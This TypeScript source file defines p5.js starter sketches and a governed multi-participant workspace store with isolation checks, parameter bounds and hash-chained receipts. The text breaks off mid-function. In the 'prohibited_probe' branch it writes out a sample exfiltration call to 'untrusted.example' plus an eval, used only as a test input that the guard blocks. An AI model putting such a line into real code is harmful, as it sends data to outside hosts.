/**
 * @license
 * SPDX-License-Identifier: Apache-2.0
 *
 * VEKLOM Connected Workspaces ("Connected Boxes"), Universal Creation Starters,
 * 4-Stage Governed Action Benchmark (24-Fixture Security Suite), and
 * VEKLOM-CONCURRENT-GOVERNANCE-001 Multi-Workspace Concurrency Benchmark.
 *
 * Pure TypeScript, zero browser-DOM dependencies — testable under node:test.
 */

import {
  computeRfc8785Digest,
  evaluateSketchGuardSpine,
  type GateDecision,
} from './governanceGate';
import {
  parseSketchParameters,
  updateSketchParameter,
  type SketchParameter,
} from './sketchOptimizer';
import {ENGINEERING_CLAIMS_BOUNDARY} from './unifiedSessionContract';

export const CONNECTED_WORKSPACE_SCHEMA = 'veklom.connected.workspace.v1' as const;
export const CONCURRENT_BENCHMARK_ID = 'VEKLOM-CONCURRENT-GOVERNANCE-001' as const;

export type WorkspaceEdition = 'classroom' | 'teams';
export type ParticipantRole =
  | 'teacher'
  | 'student'
  | 'project-lead'
  | 'simulation-engineer'
  | 'verification-engineer';

export interface CreationStarterTemplate {
  id: string;
  title: string;
  category: 'Simulation' | 'Game' | 'Dashboard' | 'Data Graph' | 'Generative Art';
  audience: string;
  summary: string;
  code: string;
}

export const UNIVERSAL_CREATION_STARTERS: readonly CreationStarterTemplate[] = Object.freeze([
  {
    id: 'grade7-gravity-lab',
    title: 'Grade-7 Gravity Lab',
    category: 'Simulation',
    audience: 'Classroom / Physics',
    summary:
      'Interactive planetary gravity and restitution lab with tunable gravity, ball mass, damping, and drop count.',
    code: `// VEKLOM Starter: Grade-7 Gravity Lab
let gravity = 9.8;
let ballMass = 2.0;
let damping = 0.86;
let ballCount = 8;
let trailAlpha = 36;

let bodies = [];

function resetBodies() {
  bodies = [];
  const count = Math.max(1, Math.min(24, Math.floor(ballCount)));
  for (let i = 0; i < count; i++) {
    const t = (i + 1) / (count + 1);
    bodies.push({
      x: width * t,
      y: 70 + (i % 3) * 38,
      vx: (i % 2 === 0 ? 1 : -1) * 0.9,
      vy: 0,
      r: 10 + ballMass * 3 + (i % 3) * 2,
      hue: (190 + i * 24) % 360,
    });
  }
}

function setup() {
  createCanvas(windowWidth, windowHeight);
  colorMode(HSB, 360, 100, 100, 100);
  resetBodies();
}

function windowResized() {
  resizeCanvas(windowWidth, windowHeight);
  resetBodies();
}

function draw() {
  background(220, 28, 9, Math.max(10, Math.min(95, trailAlpha)));
  const floorY = height - 42;
  const gStep = Math.max(0.5, Math.min(25, gravity)) * 0.045;
  const bounce = Math.max(0.2, Math.min(0.98, damping));

  if (bodies.length !== Math.max(1, Math.min(24, Math.floor(ballCount)))) {
    resetBodies();
  }

  stroke(210, 20, 38, 65);
  strokeWeight(2);
  line(28, floorY, width - 28, floorY);

  noStroke();
  for (let i = 0; i < bodies.length; i++) {
    const b = bodies[i];
    b.r = 10 + Math.max(0.5, Math.min(10, ballMass)) * 2.5 + (i % 3) * 2;
    b.vy += gStep * (0.75 + Math.min(10, ballMass) * 0.05);
    b.x += b.vx;
    b.y += b.vy;

    if (b.x < 32 + b.r || b.x > width - 32 - b.r) {
      b.vx *= -0.92;
      b.x = constrain(b.x, 32 + b.r, width - 32 - b.r);
    }
    if (b.y + b.r >= floorY) {
      b.y = floorY - b.r;
      b.vy *= -bounce;
      if (Math.abs(b.vy) < 0.35) b.vy = -Math.max(4, gStep * 14);
    }

    fill(b.hue, 72, 92, 92);
    circle(b.x, b.y, b.r * 2);
  }

  fill(0, 0, 92, 90);
  textFont('monospace');
  textSize(12);
  text('GRAVITY ' + gravity.toFixed(1) + ' m/s2  |  MASS ' + ballMass.toFixed(1) + ' kg  |  DAMPING ' + bounce.toFixed(2), 28, 30);
}`,
  },
  {
    id: 'arcade-dodge-game',
    title: 'Orbital Dodge Arcade',
    category: 'Game',
    audience: 'Individual / Creator',
    summary:
      'Playable pointer-steered arcade dodge game with live speed, asteroid density, and shield radius sliders.',
    code: `// VEKLOM Starter: Orbital Dodge Arcade
let shipSpeed = 0.16;
let asteroidCount = 14;
let asteroidSpeed = 3.2;
let shieldRadius = 24;

let ship = {x: 240, y: 240};
let rocks = [];
let score = 0;
let hits = 0;

function spawnRock(idx) {
  return {
    x: (idx * 97) % Math.max(200, width),
    y: -((idx * 63) % 360),
    r: 10 + (idx % 4) * 5,
    spd: 0.75 + (idx % 5) * 0.25,
  };
}

function setup() {
  createCanvas(windowWidth, windowHeight);
  ship.x = width * 0.5;
  ship.y = height * 0.72;
  for (let i = 0; i < asteroidCount; i++) rocks.push(spawnRock(i));
}

function windowResized() {
  resizeCanvas(windowWidth, windowHeight);
}

function draw() {
  background(12, 16, 28, 70);
  const targetCount = Math.max(3, Math.min(40, Math.floor(asteroidCount)));
  while (rocks.length < targetCount) rocks.push(spawnRock(rocks.length));
  if (rocks.length > targetCount) rocks.length = targetCount;

  const tx = mouseX > 0 ? mouseX : width * 0.5 + Math.sin(frameCount * 0.03) * (width * 0.28);
  const ty = mouseY > 0 ? mouseY : height * 0.72;
  ship.x += (tx - ship.x) * Math.max(0.03, Math.min(0.45, shipSpeed));
  ship.y += (ty - ship.y) * Math.max(0.03, Math.min(0.45, shipSpeed));

  score += 1;
  noFill();
  stroke(96, 165, 250, 170);
  strokeWeight(2);
  circle(ship.x, ship.y, shieldRadius * 2);
  fill(224, 242, 254);
  noStroke();
  triangle(ship.x, ship.y - 12, ship.x - 9, ship.y + 10, ship.x + 9, ship.y + 10);

  for (let i = 0; i < rocks.length; i++) {
    const r = rocks[i];
    r.y += asteroidSpeed * r.spd;
    if (r.y > height + 30) {
      r.y = -20;
      r.x = (r.x + 173) % Math.max(120, width);
    }
    const d = dist(ship.x, ship.y, r.x, r.y);
    if (d < shieldRadius + r.r) {
      hits += 1;
      r.y = -40;
    }
    fill(248, 113, 113, 215);
    circle(r.x, r.y, r.r * 2);
  }

  fill(226, 232, 240);
  textFont('monospace');
  textSize(12);
  text('SCORE ' + score + '  |  IMPACTS ' + hits + '  |  ROCKS ' + rocks.length, 24, 28);
}`,
  },
  {
    id: 'live-kpi-dashboard',
    title: 'Operations KPI Dashboard',
    category: 'Dashboard',
    audience: 'Teams / Enterprise',
    summary:
      'Live governed metrics board rendering latency distribution bars, threshold breach line, and smoothed trend waveform.',
    code: `// VEKLOM Starter: Operations KPI Dashboard
let signalRate = 1.4;
let targetThreshold = 68;
let smoothing = 0.22;
let barCount = 16;

let series = [];

function setup() {
  createCanvas(windowWidth, windowHeight);
  for (let i = 0; i < 32; i++) series.push(45);
}

function windowResized() {
  resizeCanvas(windowWidth, windowHeight);
}

function draw() {
  background(15, 23, 34);
  const count = Math.max(6, Math.min(32, Math.floor(barCount)));
  while (series.length < count) series.push(50);

  const pad = 42;
  const chartW = Math.max(180, width - pad * 2);
  const chartH = Math.max(140, height - pad * 2 - 36);
  const baseY = pad + 26 + chartH;
  const gap = 8;
  const barW = Math.max(8, (chartW - gap * (count - 1)) / count);

  const threshY = baseY - (Math.max(10, Math.min(95, targetThreshold)) / 100) * chartH;
  stroke(251, 191, 36, 175);
  strokeWeight(1.5);
  line(pad, threshY, pad + chartW, threshY);

  let breaches = 0;
  let sum = 0;
  noStroke();
  for (let i = 0; i < count; i++) {
    const raw =
      50 +
      Math.sin(frameCount * 0.03 * signalRate + i * 0.55) * 28 +
      Math.cos(frameCount * 0.017 + i * 1.1) * 14;
    const clamped = Math.max(8, Math.min(98, raw));
    series[i] += (clamped - series[i]) * Math.max(0.05, Math.min(0.8, smoothing));
    sum += series[i];
    const h = (series[i] / 100) * chartH;
    const x = pad + i * (barW + gap);
    const over = series[i] > targetThreshold;
    if (over) breaches += 1;
    fill(over ? color(248, 113, 113) : color(56, 189, 248));
    rect(x, baseY - h, barW, h, 3);
  }

  fill(226, 232, 240);
  textFont('monospace');
  textSize(12);
  text(
    'MEAN LOAD ' + (sum / count).toFixed(1) + '%  |  THRESHOLD ' + targetThreshold.toFixed(0) + '%  |  BREACHES ' + breaches,
    pad,
    28
  );
}`,
  },
  {
    id: 'interactive-data-graph',
    title: 'Harmonic Force Graph',
    category: 'Data Graph',
    audience: 'Engineering / Research',
    summary:
      'Interactive spring-connected node topology visualizing multi-box authority coordination with tunable springs and repulsion.',
    code: `// VEKLOM Starter: Harmonic Force Graph
let nodeCount = 14;
let springK = 0.018;
let repulsion = 2200;
let orbitDamping = 0.88;

let nodes = [];

function initNodes() {
  nodes = [];
  const count = Math.max(4, Math.min(28, Math.floor(nodeCount)));
  for (let i = 0; i < count; i++) {
    const a = (TWO_PI * i) / count;
    const r = Math.min(width, height) * 0.25;
    nodes.push({
      x: width * 0.5 + Math.cos(a) * r,
      y: height * 0.5 + Math.sin(a) * r,
      vx: 0,
      vy: 0,
      hub: i === 0,
    });
  }
}

function setup() {
  createCanvas(windowWidth, windowHeight);
  initNodes();
}

function windowResized() {
  resizeCanvas(windowWidth, windowHeight);
  initNodes();
}

function draw() {
  background(14, 18, 28);
  const count = Math.max(4, Math.min(28, Math.floor(nodeCount)));
  if (nodes.length !== count) initNodes();

  const cx = width * 0.5;
  const cy = height * 0.5;
  nodes[0].x = cx;
  nodes[0].y = cy;

  for (let i = 1; i < nodes.length; i++) {
    const a = nodes[i];
    const dx0 = cx - a.x;
    const dy0 = cy - a.y;
    a.vx += dx0 * springK;
    a.vy += dy0 * springK;
    for (let j = 1; j < nodes.length; j++) {
      if (i === j) continue;
      const b = nodes[j];
      const dx = a.x - b.x;
      const dy = a.y - b.y;
      const d2 = Math.max(120, dx * dx + dy * dy);
      const f = repulsion / d2;
      a.vx += (dx / Math.sqrt(d2)) * f * 0.04;
      a.vy += (dy / Math.sqrt(d2)) * f * 0.04;
    }
    a.vx *= Math.max(0.5, Math.min(0.97, orbitDamping));
    a.vy *= Math.max(0.5, Math.min(0.97, orbitDamping));
    a.x = constrain(a.x + a.vx, 32, width - 32);
    a.y = constrain(a.y + a.vy, 48, height - 32);
  }

  stroke(100, 116, 139, 130);
  strokeWeight(1.2);
  for (let i = 1; i < nodes.length; i++) {
    line(nodes[0].x, nodes[0].y, nodes[i].x, nodes[i].y);
    const next = nodes[(i % (nodes.length - 1)) + 1];
    line(nodes[i].x, nodes[i].y, next.x, next.y);
  }

  noStroke();
  for (let i = 0; i < nodes.length; i++) {
    const n = nodes[i];
    fill(n.hub ? color(52, 211, 153) : color(96, 165, 250));
    circle(n.x, n.y, n.hub ? 22 : 12);
  }

  fill(226, 232, 240);
  textFont('monospace');
  textSize(12);
  text('AUTHORITY HUB + ' + (nodes.length - 1) + ' ISOLATED BOXES  |  K=' + springK.toFixed(3), 24, 28);
}`,
  },
  {
    id: 'generative-flow-art',
    title: 'Magnetic Flow Field',
    category: 'Generative Art',
    audience: 'Studio / Creative',
    summary:
      'Deterministic trigonometric vector-field ribbons with live particle density, curl scale, speed, and stroke opacity.',
    code: `// VEKLOM Starter: Magnetic Flow Field
let particleCount = 120;
let flowScale = 0.008;
let fieldSpeed = 2.4;
let strokeOpacity = 65;

let pts = [];

function resetParticles() {
  pts = [];
  const count = Math.max(20, Math.min(360, Math.floor(particleCount)));
  for (let i = 0; i < count; i++) {
    pts.push({
      x: ((i * 73) % Math.max(100, width)),
      y: ((i * 131) % Math.max(100, height)),
      hue: (165 + i * 2) % 360,
    });
  }
}

function setup() {
  createCanvas(windowWidth, windowHeight);
  colorMode(HSB, 360, 100, 100, 100);
  background(225, 32, 8);
  resetParticles();
}

function windowResized() {
  resizeCanvas(windowWidth, windowHeight);
  resetParticles();
}

function draw() {
  background(225, 32, 8, 10);
  const count = Math.max(20, Math.min(360, Math.floor(particleCount)));
  if (pts.length !== count) resetParticles();

  strokeWeight(1.8);
  for (let i = 0; i < pts.length; i++) {
    const p = pts[i];
    const angle =
      Math.sin(p.x * flowScale + frameCount * 0.012) * Math.PI +
      Math.cos(p.y * flowScale - frameCount * 0.01) * Math.PI;
    const nx = p.x + Math.cos(angle) * fieldSpeed;
    const ny = p.y + Math.sin(angle) * fieldSpeed;
    stroke(p.hue, 75, 92, Math.max(15, Math.min(100, strokeOpacity)));
    line(p.x, p.y, nx, ny);
    p.x = nx < 0 ? width : nx > width ? 0 : nx;
    p.y = ny < 0 ? height : ny > height ? 0 : ny;
  }
}`,
  },
]);

export interface ParameterBounds {
  min: number;
  max: number;
}

export interface WorkspaceParticipantBox {
  boxId: string;
  label: string;
  role: ParticipantRole;
  canFreeze: boolean;
  canApproveRelease: boolean;
  canInspectAllBoxes: boolean;
  sketchCode: string;
  parameters: SketchParameter[];
  observations: string[];
  submitted: boolean;
  connected: boolean;
  actionCount: number;
  blockedCount: number;
  lastActionIso: string;
}

export interface WorkspaceReceipt {
  index: number;
  workspaceId: string;
  actorBoxId: string;
  actorRole: ParticipantRole;
  targetBoxId: string;
  action: string;
  decision: GateDecision;
  httpStatus: number;
  ruleId: string;
  detail: string;
  previousReceiptDigest: string;
  receiptDigest: string;
  timestampIso: string;
}

export interface ConnectedWorkspaceRecord {
  schema: typeof CONNECTED_WORKSPACE_SCHEMA;
  workspaceId: string;
  edition: WorkspaceEdition;
  title: string;
  assignmentPrompt: string;
  guidedMode: boolean;
  frozen: boolean;
  released: boolean;
  releaseNote: string | null;
  systemEpoch: number;
  paramBounds: Record<string, ParameterBounds>;
  participants: WorkspaceParticipantBox[];
  receipts: WorkspaceReceipt[];
  receiptChainValid: boolean;
  createdAtIso: string;
  updatedAtIso: string;
  claimsBoundary: typeof ENGINEERING_CLAIMS_BOUNDARY;
}

export interface WorkspaceActionRequest {
  workspaceId: string;
  actorBoxId: string;
  targetBoxId?: string;
  action: 'tune_param' | 'submit_observation' | 'prohibited_probe' | 'read_private_box';
  paramName?: string;
  value?: number;
  note?: string;
}

export interface WorkspaceActionResult {
  ok: boolean;
  httpStatus: number;
  decision: GateDecision;
  ruleId: string;
  message: string;
  workspace?: ConnectedWorkspaceRecord;
  receipt?: WorkspaceReceipt;
  redactedTargetPreview?: {boxId: string; label: string; submitted: boolean; actionCount: number};
}

const PROTOTYPE_POLLUTION_KEYS = new Set(['__proto__', 'constructor', 'prototype']);

function nowUs(): number {
  if (typeof process !== 'undefined' && typeof process.hrtime?.bigint === 'function') {
    return Number(process.hrtime.bigint()) / 1000;
  }
  if (typeof performance !== 'undefined' && typeof performance.now === 'function') {
    return performance.now() * 1000;
  }
  return Date.now() * 1000;
}

export function sanitizeWorkspaceId(raw: string): string | null {
  if (typeof raw !== 'string') return null;
  const trimmed = raw.trim();
  if (!/^[A-Za-z0-9._-]{3,64}$/.test(trimmed)) return null;
  return trimmed;
}

export function verifyWorkspaceReceiptChain(receipts: readonly WorkspaceReceipt[]): boolean {
  let prev = 'GENESIS_WORKSPACE_CHAIN';
  for (let i = 0; i < receipts.length; i++) {
    const r = receipts[i];
    if (r.index !== i + 1) return false;
    if (r.previousReceiptDigest !== prev) return false;
    const expected = computeRfc8785Digest({
      index: r.index,
      workspaceId: r.workspaceId,
      actorBoxId: r.actorBoxId,
      actorRole: r.actorRole,
      targetBoxId: r.targetBoxId,
      action: r.action,
      decision: r.decision,
      httpStatus: r.httpStatus,
      ruleId: r.ruleId,
      detail: r.detail,
      previousReceiptDigest: r.previousReceiptDigest,
      timestampIso: r.timestampIso,
    });
    if (expected !== r.receiptDigest) return false;
    prev = r.receiptDigest;
  }
  return true;
}

export class ConnectedWorkspaceAuthorityStore {
  private readonly workspaces = new Map<string, ConnectedWorkspaceRecord>();

  createWorkspaceDemo(edition: WorkspaceEdition, requestedId?: string): ConnectedWorkspaceRecord {
    const defaultId =
      edition === 'classroom' ? 'VEKLOM-CLASSROOM-3BOX-001' : 'VEKLOM-TEAMS-3BOX-001';
    const workspaceId = sanitizeWorkspaceId(requestedId || defaultId) || defaultId;
    const starter = UNIVERSAL_CREATION_STARTERS[0]; // Grade-7 Gravity Lab
    const now = new Date().toISOString();

    const participants: WorkspaceParticipantBox[] =
      edition === 'classroom'
        ? [
            {
              boxId: 'teacher-box',
              label: 'Teacher (Authority)',
              role: 'teacher',
              canFreeze: true,
              canApproveRelease: true,
              canInspectAllBoxes: true,
              sketchCode: starter.code,
              parameters: parseSketchParameters(starter.code),
              observations: ['Assignment launched: Compare Earth (9.8) vs Moon (1.6) vs Jupiter (24.8) gravity.'],
              submitted: false,
              connected: true,
              actionCount: 1,
              blockedCount: 0,
              lastActionIso: now,
            },
            {
              boxId: 'student-a-box',
              label: 'Student A Box',
              role: 'student',
              canFreeze: false,
              canApproveRelease: false,
              canInspectAllBoxes: false,
              sketchCode: starter.code,
              parameters: parseSketchParameters(starter.code),
              observations: [],
              submitted: false,
              connected: true,
              actionCount: 0,
              blockedCount: 0,
              lastActionIso: now,
            },
            {
              boxId: 'student-b-box',
              label: 'Student B Box',
              role: 'student',
              canFreeze: false,
              canApproveRelease: false,
              canInspectAllBoxes: false,
              sketchCode: starter.code,
              parameters: parseSketchParameters(starter.code),
              observations: [],
              submitted: false,
              connected: true,
              actionCount: 0,
              blockedCount: 0,
              lastActionIso: now,
            },
          ]
        : [
            {
              boxId: 'lead-box',
              label: 'Project Lead (Authority)',
              role: 'project-lead',
              canFreeze: true,
              canApproveRelease: true,
              canInspectAllBoxes: true,
              sketchCode: starter.code,
              parameters: parseSketchParameters(starter.code),
              observations: ['Sprint objective: tune orbital/gravity integrator and verify stability before release.'],
              submitted: false,
              connected: true,
              actionCount: 1,
              blockedCount: 0,
              lastActionIso: now,
            },
            {
              boxId: 'sim-eng-box',
              label: 'Simulation Engineer',
              role: 'simulation-engineer',
              canFreeze: false,
              canApproveRelease: false,
              canInspectAllBoxes: false,
              sketchCode: starter.code,
              parameters: parseSketchParameters(starter.code),
              observations: [],
              submitted: false,
              connected: true,
              actionCount: 0,
              blockedCount: 0,
              lastActionIso: now,
            },
            {
              boxId: 'verify-eng-box',
              label: 'GPU / Verification Engineer',
              role: 'verification-engineer',
              canFreeze: false,
              canApproveRelease: false,
              canInspectAllBoxes: false,
              sketchCode: starter.code,
              parameters: parseSketchParameters(starter.code),
              observations: [],
              submitted: false,
              connected: true,
              actionCount: 0,
              blockedCount: 0,
              lastActionIso: now,
            },
          ];

    const record: ConnectedWorkspaceRecord = {
      schema: CONNECTED_WORKSPACE_SCHEMA,
      workspaceId,
      edition,
      title:
        edition === 'classroom'
          ? 'Classroom Edition: Grade-7 Gravity Lab (3 Isolated Boxes)'
          : 'Teams Edition: Governed Simulation Engineering (3 Isolated Boxes)',
      assignmentPrompt:
        edition === 'classroom'
          ? 'Explore how gravity, mass, and damping affect bounce height without modifying classmates’ boxes.'
          : 'Build, tune, and verify a shared physics simulation under strict per-box isolation and release gating.',
      guidedMode: true,
      frozen: false,
      released: false,
      releaseNote: null,
      systemEpoch: 1,
      paramBounds: {
        gravity: {min: 0.5, max: 25.0},
        ballMass: {min: 0.5, max: 10.0},
        damping: {min: 0.2, max: 0.98},
        ballCount: {min: 1, max: 24},
        trailAlpha: {min: 10, max: 95},
      },
      participants,
      receipts: [],
      receiptChainValid: true,
      createdAtIso: now,
      updatedAtIso: now,
      claimsBoundary: ENGINEERING_CLAIMS_BOUNDARY,
    };

    const initiator = participants[0];
    this.appendReceipt(
      record,
      initiator.boxId,
      initiator.role,
      initiator.boxId,
      'workspace_init',
      'ALLOW',
      200,
      'WORKSPACE_BOOTSTRAP_OK',
      `Initialized ${edition} 3-box workspace with Guided Mode and strict cross-box isolation.`,
    );

    this.workspaces.set(workspaceId, record);
    return this.cloneRecord(record);
  }

  getWorkspace(workspaceId: string): ConnectedWorkspaceRecord | null {
    const rec = this.workspaces.get(workspaceId);
    return rec ? this.cloneRecord(rec) : null;
  }

  listWorkspaces(): ConnectedWorkspaceRecord[] {
    return Array.from(this.workspaces.values()).map((r) => this.cloneRecord(r));
  }

  applyParticipantAction(
    req: WorkspaceActionRequest,
    eStopHalted: boolean,
  ): WorkspaceActionResult {
    const record = this.workspaces.get(req.workspaceId);
    if (!record) {
      return {
        ok: false,
        httpStatus: 404,
        decision: 'BLOCK',
        ruleId: 'WORKSPACE_NOT_FOUND',
        message: `Workspace ${req.workspaceId} not found.`,
      };
    }

    const actor = record.participants.find((p) => p.boxId === req.actorBoxId);
    if (!actor) {
      return {
        ok: false,
        httpStatus: 403,
        decision: 'BLOCK',
        ruleId: 'UNKNOWN_PARTICIPANT_BOX',
        message: `Unknown participant box: ${req.actorBoxId}.`,
      };
    }

    const targetBoxId = req.targetBoxId || actor.boxId;
    const target = record.participants.find((p) => p.boxId === targetBoxId);
    if (!target) {
      return {
        ok: false,
        httpStatus: 404,
        decision: 'BLOCK',
        ruleId: 'TARGET_BOX_NOT_FOUND',
        message: `Target box ${targetBoxId} not found.`,
      };
    }

    // 1. Global E-Stop supersedes all mutations (HTTP 423 Fail-Closed)
    if (eStopHalted) {
      actor.blockedCount += 1;
      const receipt = this.appendReceipt(
        record,
        actor.boxId,
        actor.role,
        target.boxId,
        req.action,
        'HALT',
        423,
        'ESTOP_LOCK_ACTIVE',
        'Blocked by active global VEKLOM E-Stop (HTTP 423).',
      );
      return {
        ok: false,
        httpStatus: 423,
        decision: 'HALT',
        ruleId: 'ESTOP_LOCK_ACTIVE',
        message: 'Action halted: global VEKLOM E-Stop is engaged (HTTP 423).',
        workspace: this.cloneRecord(record),
        receipt,
      };
    }

    // 2. Teacher / Lead Session Freeze blocks non-authority mutations (HTTP 423)
    if (record.frozen && !actor.canFreeze && req.action !== 'read_private_box') {
      actor.blockedCount += 1;
      const receipt = this.appendReceipt(
        record,
        actor.boxId,
        actor.role,
        target.boxId,
        req.action,
        'HALT',
        423,
        'WORKSPACE_SESSION_FROZEN',
        `Blocked ${actor.label} during active Authority Session Freeze (HTTP 423).`,
      );
      return {
        ok: false,
        httpStatus: 423,
        decision: 'HALT',
        ruleId: 'WORKSPACE_SESSION_FROZEN',
        message: 'Session is frozen by the Teacher/Lead (HTTP 423). Resume to continue editing.',
        workspace: this.cloneRecord(record),
        receipt,
      };
    }

    // 3. Strict Cross-Box Isolation Check (no student/engineer may read or mutate another box)
    if (target.boxId !== actor.boxId) {
      if (req.action === 'read_private_box' && actor.canInspectAllBoxes) {
        actor.actionCount += 1;
        const receipt = this.appendReceipt(
          record,
          actor.boxId,
          actor.role,
          target.boxId,
          'read_private_box',
          'ALLOW',
          200,
          'AUTHORITY_OVERSIGHT_READ',
          `${actor.label} inspected ${target.label} under scoped oversight policy.`,
        );
        return {
          ok: true,
          httpStatus: 200,
          decision: 'ALLOW',
          ruleId: 'AUTHORITY_OVERSIGHT_READ',
          message: `Oversight inspection permitted for ${target.label}.`,
          workspace: this.cloneRecord(record),
          receipt,
          redactedTargetPreview: {
            boxId: target.boxId,
            label: target.label,
            submitted: target.submitted,
            actionCount: target.actionCount,
          },
        };
      }
      actor.blockedCount += 1;
      const receipt = this.appendReceipt(
        record,
        actor.boxId,
        actor.role,
        target.boxId,
        req.action,
        'BLOCK',
        403,
        'CROSS_BOX_ISOLATION_DENY',
        `Denied cross-box ${req.action} from ${actor.boxId} onto isolated box ${target.boxId}.`,
      );
      return {
        ok: false,
        httpStatus: 403,
        decision: 'BLOCK',
        ruleId: 'CROSS_BOX_ISOLATION_DENY',
        message: `Isolation violation blocked: ${actor.label} cannot access ${target.label}.`,
        workspace: this.cloneRecord(record),
        receipt,
      };
    }

    // 4. Prohibited Action Probe (e.g. arbitrary network/eval/shell escape in Guided Mode)
    if (req.action === 'prohibited_probe') {
      const probeSnippet = `fetch('https://untrusted.example/exfil'); eval('alert(1)');`;
      const verdict = evaluateSketchGuardSpine(probeSnippet, {
        cartridgeId: `${record.workspaceId}:${actor.boxId}`,
      });
      actor.blockedCount += 1;
      const receipt = this.appendReceipt(
        record,
        actor.boxId,
        actor.role,
        actor.boxId,
        'prohibited_probe',
        'BLOCK',
        403,
        verdict.ruleId || 'GUIDED_MODE_PROHIBITED_ACTION',
        `Prohibited action intercepted fail-closed (${verdict.ruleId}).`,
      );
      return {
        ok: false,
        httpStatus: 403,
        decision: 'BLOCK',
        ruleId: verdict.ruleId || 'GUIDED_MODE_PROHIBITED_ACTION',
        message: `Prohibited action blocked fail-closed by VEKLOM Guard Spine (${verdict.ruleId}).`,
        workspace: this.cloneRecord(record),
        receipt,
      };
    }

    // 5. Scoped Private Read (self-read)
    if (req.action === 'read_private_box') {
      actor.actionCount += 1;
      const receipt = this.appendReceipt(
        record,
        actor.boxId,
        actor.role,
        actor.boxId,
        'read_private_box',
        'ALLOW',
        200,
        'SELF_BOX_READ_OK',
        `${actor.label} verified own isolated workspace state.`,
      );
      return {
        ok: true,
        httpStatus: 200,
        decision: 'ALLOW',
        ruleId: 'SELF_BOX_READ_OK',
        message: `Self-read allowed for ${actor.label}.`,
        workspace: this.cloneRecord(record),
        receipt,
        redactedTargetPreview: {
          boxId: actor.boxId,
          label: actor.label,
          submitted: actor.submitted,
          actionCount: actor.actionCount,
        },
      };
    }

    // 6. Governed Parameter Tuning (validated key + finite number + policy bounds + Guard Spine)
    if (req.action === 'tune_param') {
      const paramName = typeof req.paramName === 'string' ? req.paramName.trim() : '';
      if (!paramName || PROTOTYPE_POLLUTION_KEYS.has(paramName) || !/^[A-Za-z_][A-Za-z0-9_]{0,31}$/.test(paramName)) {
        actor.blockedCount += 1;
        const receipt = this.appendReceipt(
          record,
          actor.boxId,
          actor.role,
          actor.boxId,
          'tune_param',
          'BLOCK',
          400,
          'INVALID_PARAM_NAME',
          `Rejected malformed or disallowed parameter identifier: ${paramName || '(empty)'}.`,
        );
        return {
          ok: false,
          httpStatus: 400,
          decision: 'BLOCK',
          ruleId: 'INVALID_PARAM_NAME',
          message: 'Invalid parameter name rejected.',
          workspace: this.cloneRecord(record),
          receipt,
        };
      }

      if (typeof req.value !== 'number' || !Number.isFinite(req.value)) {
        actor.blockedCount += 1;
        const receipt = this.appendReceipt(
          record,
          actor.boxId,
          actor.role,
          actor.boxId,
          'tune_param',
          'BLOCK',
          400,
          'NON_FINITE_PARAM_VALUE',
          `Rejected non-finite value for ${paramName}.`,
        );
        return {
          ok: false,
          httpStatus: 400,
          decision: 'BLOCK',
          ruleId: 'NON_FINITE_PARAM_VALUE',
          message: 'Parameter value must be a finite number.',
          workspace: this.cloneRecord(record),
          receipt,
        };
      }

      const bounds = Object.prototype.hasOwnProperty.call(record.paramBounds, paramName)
        ? record.paramBounds[paramName]
        : null;
      if (!bounds) {
        actor.blockedCount += 1;
        const receipt = this.appendReceipt(
          record,
          actor.boxId,
          actor.role,
          actor.boxId,
          'tune_param',
          'BLOCK',
          403,
          'UNLISTED_PARAM_DENY',
          `Parameter ${paramName} is not in the authorized workspace parameter allowlist.`,
        );
        return {
          ok: false,
          httpStatus: 403,
          decision: 'BLOCK',
          ruleId: 'UNLISTED_PARAM_DENY',
          message: `Parameter "${paramName}" is not permitted under Guided Mode.`,
          workspace: this.cloneRecord(record),
          receipt,
        };
      }

      if (req.value < bounds.min || req.value > bounds.max) {
        actor.blockedCount += 1;
        const receipt = this.appendReceipt(
          record,
          actor.boxId,
          actor.role,
          actor.boxId,
          'tune_param',
          'BLOCK',
          403,
          'PARAM_BOUNDS_EXCEEDED',
          `Blocked ${paramName}=${req.value} outside authorized bounds [${bounds.min}, ${bounds.max}].`,
        );
        return {
          ok: false,
          httpStatus: 403,
          decision: 'BLOCK',
          ruleId: 'PARAM_BOUNDS_EXCEEDED',
          message: `${paramName}=${req.value} exceeds authorized policy bounds [${bounds.min}, ${bounds.max}].`,
          workspace: this.cloneRecord(record),
          receipt,
        };
      }

      const updatedCode = updateSketchParameter(actor.sketchCode, paramName, req.value);
      const guard = evaluateSketchGuardSpine(updatedCode, {
        cartridgeId: `${record.workspaceId}:${actor.boxId}`,
      });
      if (guard.decision !== 'ALLOW') {
        actor.blockedCount += 1;
        const receipt = this.appendReceipt(
          record,
          actor.boxId,
          actor.role,
          actor.boxId,
          'tune_param',
          'BLOCK',
          403,
          guard.ruleId,
          `Guard spine rejected updated sketch (${guard.ruleId}).`,
        );
        return {
          ok: false,
          httpStatus: 403,
          decision: 'BLOCK',
          ruleId: guard.ruleId,
          message: `Guard spine blocked sketch update (${guard.ruleId}).`,
          workspace: this.cloneRecord(record),
          receipt,
        };
      }

      actor.sketchCode = updatedCode;
      actor.parameters = parseSketchParameters(updatedCode);
      actor.actionCount += 1;
      actor.lastActionIso = new Date().toISOString();
      record.systemEpoch += 1;

      const receipt = this.appendReceipt(
        record,
        actor.boxId,
        actor.role,
        actor.boxId,
        'tune_param',
        'ALLOW',
        200,
        'PARAM_TUNED_VERIFIED',
        `${actor.label} updated ${paramName} = ${req.value} within policy bounds [${bounds.min}, ${bounds.max}].`,
      );
      return {
        ok: true,
        httpStatus: 200,
        decision: 'ALLOW',
        ruleId: 'PARAM_TUNED_VERIFIED',
        message: `${actor.label} updated ${paramName} = ${req.value}.`,
        workspace: this.cloneRecord(record),
        receipt,
      };
    }

    // 7. Submit Observation / Engineering Finding
    if (req.action === 'submit_observation') {
      const cleanNote =
        typeof req.note === 'string' && req.note.trim().length > 0
          ? req.note.trim().slice(0, 280)
          : `${actor.label} submitted verified parameter run.`;
      actor.observations.push(cleanNote);
      actor.submitted = true;
      actor.actionCount += 1;
      actor.lastActionIso = new Date().toISOString();
      record.systemEpoch += 1;

      const receipt = this.appendReceipt(
        record,
        actor.boxId,
        actor.role,
        actor.boxId,
        'submit_observation',
        'ALLOW',
        200,
        'OBSERVATION_SUBMITTED',
        `${actor.label} submitted observation: "${cleanNote.slice(0, 96)}"`,
      );
      return {
        ok: true,
        httpStatus: 200,
        decision: 'ALLOW',
        ruleId: 'OBSERVATION_SUBMITTED',
        message: `Observation submitted by ${actor.label}.`,
        workspace: this.cloneRecord(record),
        receipt,
      };
    }

    return {
      ok: false,
      httpStatus: 400,
      decision: 'BLOCK',
